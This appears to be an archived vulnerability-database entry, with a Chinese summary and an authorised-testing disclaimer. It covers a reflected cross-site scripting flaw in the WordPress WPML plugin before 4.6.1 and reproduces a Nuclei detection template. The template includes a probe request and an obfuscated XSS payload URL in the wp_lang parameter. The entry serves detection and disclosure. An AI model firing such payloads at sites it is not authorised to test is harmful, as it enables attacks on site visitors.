---
title: 'wpml-xss: WordPress Plugin WPML Version < 4.6.1 Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Plugin WPML
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpml-xss.yaml
biupoc_url: https://poc.biu.life/ti/JJDb30fRIltJtNbAzgvWwEMqxHMN_kqza8rTFuhER_yxAwBIP2E93HOi2bXlfukV2B5r3TDz4Hzq3lD9vEo9F2UTfjGpRt5clIB39CBBVLKaSKV7bOOShZw_Prg
references:
- https://wpml.org/changelog/2023/03/wpml-4-6-1-important-security-update/
- https://wpscan.com/vulnerability/b9cc519c-7ec2-42c3-9f42-01e928e12139/
- https://patchstack.com/database/wordpress/plugin/wpml/vulnerability/wordpress-wpml-plugin-4-6-1-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpml/wpml-461-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/issues/7160
- https://wpml.org/version/wpml-4-6-1/
---

# wpml-xss: WordPress Plugin WPML Version < 4.6.1 Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JJDb30fRIltJtNbAzgvWwEMqxHMN_kqza8rTFuhER_yxAwBIP2E93HOi2bXlfukV2B5r3TDz4Hzq3lD9vEo9F2UTfjGpRt5clIB39CBBVLKaSKV7bOOShZw_Prg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Plugin WPML
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Plugin WPML Version < 4.6.1 is vulnerable to RXSS via wp_lang parameter.

## PoC

```yaml
id: wpml-xss

info:
  name: WordPress Plugin WPML Version < 4.6.1 Cross-Site Scripting
  author: bugvsme
  severity: medium
  description: |
    WordPress Plugin WPML Version < 4.6.1  is vulnerable to RXSS via wp_lang parameter.
  remediation: |
    Update the WPML plugin to 4.6.1 version.
  reference:
    - https://wpml.org/fr/changelog/2023/03/wpml-4-6-1-important-security-update/
    - https://twitter.com/bug_vs_me/status/1652789903766200320
  metadata:
    verified: true
    max-request: 1
  tags: xss,wp,wordpress,wpml,wp-plugin,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-login.php?wp_lang=en_US%27'

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '#039;"='
          - 'wpml_lang'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - 'host + "/wp-login.php?wp_lang=%20=id=x+type=image%20id=xss%20onfoc%3C!%3Eusin+alert(domain)%0c"'
# digest: 490a004630440220238c795c8396a00051b75072d6a88e21e008070294e80eec7ffe27cc544795fc02203ad510b727da47d90f470c0c573994ad9da2fe38967f76a98623bd3c6a58f10e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wpml-xss-wordpress-plugin-wpml-version-4-6-1-cross-site-scripting.yaml`](../../pocs/2025/2025_wpml-xss-wordpress-plugin-wpml-version-4-6-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpml-xss.yaml
- https://wpml.org/changelog/2023/03/wpml-4-6-1-important-security-update/
- https://wpscan.com/vulnerability/b9cc519c-7ec2-42c3-9f42-01e928e12139/
- https://patchstack.com/database/wordpress/plugin/wpml/vulnerability/wordpress-wpml-plugin-4-6-1-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpml/wpml-461-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/issues/7160
- https://wpml.org/version/wpml-4-6-1/
